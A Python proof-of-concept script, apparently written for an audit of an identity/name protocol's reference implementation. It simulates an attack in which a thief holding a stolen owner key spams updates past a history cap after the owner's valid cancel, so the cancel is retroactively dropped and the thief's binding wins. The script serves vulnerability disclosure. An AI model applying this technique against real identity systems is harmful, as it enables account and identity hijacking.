#!/usr/bin/env python3
"""X1 PoC: FORK #3 (D25-FIX-10) over-cap 0x10-veto forfeiture is evaluated NON-CAUSALLY (counted up to the end of the
delay window / eval_h instead of at the cancel height) and is applied to B_1 under a pending 0x13, although the text
grants B_1 forfeiture only "during a pending_rec window" (SPEC-04:213) and SPEC-04:256(b) says an owner-authored
0x10(cand_id) on B_1 "immediately aborts 0x13 and restores B_1".

Attack (hot B_1 owner key stolen; mode "none" origin, so 0x10 is the owner's only defence):
  1. thief: T_offer on its own B_2, then 0x13 on B_1 at h_13 (thief chooses delay_blocks, up to 35000 on main).
  2. owner: confirmed owner-authored 0x10(cand_id) on B_1 at h_13+10 -> per text the 0x13 is aborted, B_1 restored.
  3. thief: keeps appending routine owner-authored NAME_UPDATEs on B_1 after the cancel, inside [h_13, h_13+D),
     until B_1 exceeds max_name_history_entries (the cancel itself was within the cap when it confirmed).
  4. thief: Step-3 activation update on B_2 at h_13+D.
Reference: `if not self._binding_history_over_cap(nrec_rb1, win_end_r): rb_cancel_sources.append(act_ni)` drops the
already-confirmed 0x10 -> the 0x13 matures -> origin ADMITs with the thief's B_2 as active binding (identity hijack).
The same chain evaluated historically right after the cancel shows B_1 restored (retroactive flip).

Cap simulated with the spec-sanctioned harness override `max_history_steps` (SPEC-02:38, RUNNERS.md:42).
Base vector: d11-0x13-voluntary-rebind-mode-none-exact-maturity-step3-admit (S1:312).
Usage: python -P -s poc_overcap_veto_retroactive_0x13_hijack.py [checkout]
"""
from __future__ import annotations

import copy
import hashlib
import os
import sys

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import x1lib as X  # noqa: E402

BASE = "d11-0x13-voluntary-rebind-mode-none-exact-maturity-step3-admit"
B1, B2 = "id/alice-v1", "id/alice-v2"
DER = "3044022011111111111111111111111111111111111111111111111111111111111111110220222222222222222222222222222222222222222222222222222222222222222201"


def h32(s: str) -> str:
    return hashlib.sha256(s.encode()).hexdigest()


def _witness_like(ch: dict, prev: dict) -> list:
    """Reuse the witness shape of the tx that created `prev` (same owner script) when present."""
    ptx = ch["txs"].get(prev["txid"])
    if isinstance(ptx, dict):
        for ii in ptx.get("inputs", []):
            if isinstance(ii.get("witness"), list) and ii.get("prevout_script_pubkey_hex", "")[:2] in ("52", "53"):
                return copy.deepcopy(ii["witness"])
    return [DER, prev["owner_policy"]["pk"]]


def add_b1_update(ch: dict, prev: dict, h: int, tag: str, opret: str | None = None) -> dict:
    bh = h32(f"x1-blk-{h}")
    ch["blocks"][bh] = h
    txid = h32(f"x1-{tag}")
    u = {
        "block_hash": bh, "block_time": 1795210000 + 60 * (h - 749600), "confirmed_height": h, "op": "NAME_UPDATE",
        "output_script_hex": prev["output_script_hex"], "owner_policy": copy.deepcopy(prev["owner_policy"]),
        "prev_input": {"sighash_bytes": [1], "txid": prev["txid"], "vout": prev["vout"], "witness_policy": copy.deepcopy(prev["owner_policy"])},
        "txid": txid, "vout": 0,
    }
    outs = {"0": {"script_pubkey_hex": prev["output_script_hex"], "value_sat": 1000000}}
    if opret:
        u["opreturn_hex"] = opret
        outs["1"] = {"script_pubkey_hex": opret, "value_sat": 0}
    ch["txs"][txid] = {
        "block_hash": bh, "block_time": u["block_time"], "confirmed_height": h, "version": 28928,
        "inputs": [{"prev_txid": prev["txid"], "prev_vout": prev["vout"], "prevout_script_pubkey_hex": prev["output_script_hex"],
                    "script_sig_hex": "", "witness": _witness_like(ch, prev)}],
        "outputs": outs,
    }
    ch["names"][B1]["updates"].append(u)
    return u


def build(cancel: bool, n_spam: int, cap: int | None) -> dict:
    c = X.get(BASE)
    inp = c["inputs"]
    ch = inp["chain"]
    ups = ch["names"][B1]["updates"]
    u13 = ups[-1]
    assert (u13.get("opreturn_hex") or "").startswith("6a05534c4e4b134a01")
    cand_id = u13["opreturn_hex"][18:18 + 64]
    h13 = u13["confirmed_height"]
    prev = u13
    if cancel:
        prev = add_b1_update(ch, prev, h13 + 10, "cancel", "6a05534c4e4b102201" + cand_id + "00")
    for i in range(n_spam):
        prev = add_b1_update(ch, prev, h13 + 20 + i, f"spam-{i}")
        assert prev["confirmed_height"] < h13 + 144
    if cap is not None:
        inp["max_history_steps"] = cap
    return c


def main() -> int:
    X.init(sys.argv[1] if len(sys.argv) > 1 else None)
    base = X.get(BASE)
    print(f"base {BASE} ({X.anchor(base)}) expected={base['expected_verdict']} active={base['inputs']['expect_active_name']} "
          f"mode={base['inputs']['origin_bundle']['origin']['payload']['name_recovery']['mode']}")
    CAP = 4  # FIRSTUPDATE, UPDATE, 0x13, 0x10 -> the owner's cancel is the 4th entry: within the cap when it confirms
    rows = [
        ("A published (no cancel)", build(False, 0, None)),
        ("B owner 0x10 @h13+10", build(True, 0, None)),
        ("C owner 0x10 @h13+10, cap=4 (B_1 exactly at cap)", build(True, 0, CAP)),
        ("D owner 0x10 @h13+10, +2 thief updates, cap=16384", build(True, 2, None)),
        ("E owner 0x10 @h13+10, +2 thief updates, cap=4 [ATTACK]", build(True, 2, CAP)),
    ]
    out = {}
    for name, c in rows:
        r = X.origin_probe(c)
        out[name[0]] = r
        print(f"  {name:58s} -> {r['verdict']:16s} {str(r['refusal']):26s} active={r['active']} rebind={r['rebind']}")
    ch = build(True, 2, CAP)
    ch["inputs"]["at_height"] = 749615
    r_hist = X.origin_probe(ch)
    print(f"  {'F = E evaluated historically at_height=749615 (after cancel)':58s} -> {r_hist['verdict']:16s} {str(r_hist['refusal']):26s} active={r_hist['active']} rebind={r_hist['rebind']}")
    # the full canonical runner verdict for the attack with the base vector's own assertions (expect B_2 promoted)
    v_attack = X.run(build(True, 2, CAP))
    print(f"  execute_security_case(E) with base assertions expect_active_name={B2} expect_rebind_outcome=promoted -> {v_attack}")
    # ---- variant 2: pending 0x0c (rogue recovery) cancelled by the adult owner's 0x10, then B_1 pushed over the cap ----
    REC = "d19-mc3-0x10-post-emancipation-cancels-0x0c-despite-init-rotation"
    def build_rec(n_spam: int, cap: int | None) -> dict:
        c = X.get(REC)
        ch = c["inputs"]["chain"]
        ups = ch["names"]["id/child-leo"]["updates"]
        global B1
        old_b1, B1 = B1, "id/child-leo"
        try:
            prev = ups[-1]
            assert (prev.get("opreturn_hex") or "").startswith("6a05534c4e4b1022")
            for i in range(n_spam):
                prev = add_b1_update(ch, prev, prev["confirmed_height"] + 10, f"rec-spam-{i}")
                assert prev["confirmed_height"] < 750010 + 144
        finally:
            B1 = old_b1
        if cap is not None:
            c["inputs"]["max_history_steps"] = cap
        return c
    rec_rows = [("G published (adult 0x10 cancels rogue 0x0c)", build_rec(0, None)),
                ("H cap=6 (B_1 at cap when cancel confirms)", build_rec(0, 6)),
                ("I +2 later B_1 updates, cap=16384", build_rec(2, None)),
                ("J +2 later B_1 updates, cap=6 [rogue 0x0c wins]", build_rec(2, 6))]
    print(f"variant 2: {REC} ({X.anchor(X.get(REC))}) 0x0c h_rec=750010 D=144, owner 0x10 @750015")
    for name, c in rec_rows:
        r = X.origin_probe(c)
        out[name[0]] = r
        print(f"  {name:58s} -> {r['verdict']:16s} {str(r['refusal']):26s} active={r['active']} recovery={r['recovery']}")
    confirmed = (
        out["B"]["active"] == B1 and out["B"]["rebind"] == "cancelled_restored"
        and out["C"]["active"] == B1 and out["D"]["active"] == B1
        and out["E"]["verdict"] == "ADMIT_AUTONOMOUS" and out["E"]["active"] == B2 and out["E"]["rebind"] == "promoted"
        and r_hist["active"] == B1
        and out["G"]["active"] == "id/child-leo" and out["J"]["active"] == "id/leo-rec-50" and out["J"]["recovery"] == "promoted"
    )
    if confirmed:
        print("RESULT: CONFIRMED thief pushes B_1 past the history cap AFTER the owner's valid 0x10 cancel -> cancel retroactively "
              "dropped, 0x13 matures, origin ADMITs with thief-owned B_2 active (hijack); same non-causal forfeiture lets a cancelled rogue 0x0c promote (variant 2); B_1 forfeiture under pending 0x13 is code-only")
        return 0
    print("RESULT: NOT-CONFIRMED owner 0x10 cancel survives later over-cap B_1 updates")
    return 1


if __name__ == "__main__":
    try:
        sys.exit(main())
    except SystemExit:
        raise
    except Exception as e:  # noqa: BLE001
        import traceback
        traceback.print_exc()
        print(f"RESULT: NOT-CONFIRMED error {type(e).__name__}: {e}")
        sys.exit(2)
